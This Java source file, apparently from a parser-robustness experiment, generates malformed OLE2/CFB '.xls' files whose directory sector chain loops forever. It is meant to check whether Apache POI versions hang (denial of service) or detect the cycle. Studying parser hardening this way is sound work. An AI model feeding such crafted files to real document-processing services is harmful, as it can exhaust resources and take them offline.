package io.github.ssc_fort.experiments.poi;

import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;

/**
 * Crafts OLE2 / Compound File Binary (CFB) inputs for the POIFS block-chain TTT instance
 * (instance 04). Unlike the OOXML generators, this writes the raw binary container directly, so it
 * can express a <b>malformed structure POI's write API would never emit</b>: a directory-sector
 * FAT chain that forms a <b>cycle</b> of length {@code n}.
 *
 * <p>When a reader follows the directory chain from the header's first-directory-sector, a cyclic
 * chain has no ENDOFCHAIN terminator. A reader without loop detection follows it forever (a
 * denial-of-service); a hardened reader (POI ≥ recent versions has a ChainLoopDetector) detects the
 * revisit and throws quickly. The crafted file is the payload that decides which is the case for a
 * given POI version.
 *
 * <p>Pure JDK. Structure validated with the {@code olefile} CFB reader.
 */
public final class Ole2Generators {

    private Ole2Generators() {}

    private static final int SECTOR = 512;
    private static final int DIR_ENTRY = 128;
    private static final int FREESECT   = 0xFFFFFFFF;
    private static final int ENDOFCHAIN = 0xFFFFFFFE;
    private static final int FATSECT    = 0xFFFFFFFD;
    private static final int NOSTREAM   = 0xFFFFFFFF;

    /**
     * A CFB file whose directory-sector chain is a cycle of length {@code cycleLen}:
     * sectors 1..cycleLen are directory sectors with FAT edges 1->2->...->cycleLen->1.
     * Sector 0 is the FAT. {@code cycleLen >= 1} (1 = self-loop).
     */
    public static byte[] cyclicDirectoryChain(int cycleLen) {
        if (cycleLen < 1) cycleLen = 1;
        int nSectors = 1 + cycleLen;                       // sector 0 = FAT, 1..cycleLen = dir
        byte[] file = new byte[SECTOR * (1 + nSectors)];   // header + sectors
        ByteBuffer buf = ByteBuffer.wrap(file).order(ByteOrder.LITTLE_ENDIAN);

        // ---- header (sector-sized, 512 bytes) ----
        buf.put(new byte[]{(byte)0xD0,(byte)0xCF,(byte)0x11,(byte)0xE0,
                           (byte)0xA1,(byte)0xB1,(byte)0x1A,(byte)0xE1});   // signature
        buf.position(24);
        buf.putShort((short) 0x003E);   // minor version
        buf.putShort((short) 0x0003);   // major version (3 -> 512-byte sectors)
        buf.putShort((short) 0xFFFE);   // byte order
        buf.putShort((short) 0x0009);   // sector shift (2^9 = 512)
        buf.putShort((short) 0x0006);   // mini sector shift (2^6 = 64)
        buf.position(44);
        buf.putInt(1);                  // number of FAT sectors
        buf.putInt(1);                  // first directory sector location (sector 1)
        buf.putInt(0);                  // transaction signature
        buf.putInt(0x00001000);         // mini stream cutoff (4096)
        buf.putInt(ENDOFCHAIN);         // first mini FAT sector
        buf.putInt(0);                  // number of mini FAT sectors
        buf.putInt(ENDOFCHAIN);         // first DIFAT sector
        buf.putInt(0);                  // number of DIFAT sectors
        // DIFAT array (109 entries) starts at offset 76: entry 0 = FAT sector 0
        buf.position(76);
        buf.putInt(0);                  // FAT is at sector 0
        for (int i = 1; i < 109; i++) buf.putInt(FREESECT);

        // ---- sector 0: the FAT ----
        int fatOff = SECTOR * (1 + 0);           // header + sector 0
        ByteBuffer fat = ByteBuffer.wrap(file, fatOff, SECTOR).order(ByteOrder.LITTLE_ENDIAN);
        int entries = SECTOR / 4;                 // 128 entries
        int[] fatVals = new int[entries];
        for (int i = 0; i < entries; i++) fatVals[i] = FREESECT;
        fatVals[0] = FATSECT;                     // sector 0 is the FAT itself
        for (int k = 1; k <= cycleLen; k++) {
            fatVals[k] = (k < cycleLen) ? (k + 1) : 1;   // ...->cycleLen->1  (the cycle)
        }
        for (int i = 0; i < entries; i++) fat.putInt(fatVals[i]);

        // ---- sector 1: first directory sector (Root Entry + empty entries) ----
        int dirOff = SECTOR * (1 + 1);
        writeRootDirectory(file, dirOff);
        // sectors 2..cycleLen are left zeroed (valid empty directory entries)

        return file;
    }

    private static void writeRootDirectory(byte[] file, int off) {
        // Build the 128-byte entry in its own buffer (positions are relative to the entry),
        // then copy it into the file — avoids absolute-position aliasing into the header.
        byte[] entry = new byte[DIR_ENTRY];
        ByteBuffer e = ByteBuffer.wrap(entry).order(ByteOrder.LITTLE_ENDIAN);
        byte[] name = "Root Entry".getBytes(StandardCharsets.UTF_16LE);
        e.put(name);                             // name at bytes 0..(name.length-1)
        e.position(64);
        e.putShort((short) (name.length + 2));   // name length in bytes incl null terminator
        e.put((byte) 5);                         // object type: root storage
        e.put((byte) 1);                         // color: black
        e.putInt(NOSTREAM);                      // left sibling
        e.putInt(NOSTREAM);                      // right sibling
        e.putInt(NOSTREAM);                      // child
        // CLSID (16) + state bits + timestamps left zero
        e.position(116);
        e.putInt(ENDOFCHAIN);                    // starting sector of mini stream (none)
        e.putLong(0L);                           // stream size
        System.arraycopy(entry, 0, file, off, DIR_ENTRY);
    }

    /** Standalone: write ole2-cycle-<n>.xls into the directory given as arg. */
    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 4;
        byte[] data = cyclicDirectoryChain(n);
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "ole2-cycle-" + n + ".xls"), data);
        System.out.println("ole2-cycle(" + n + ") = " + data.length + " bytes");
    }
}
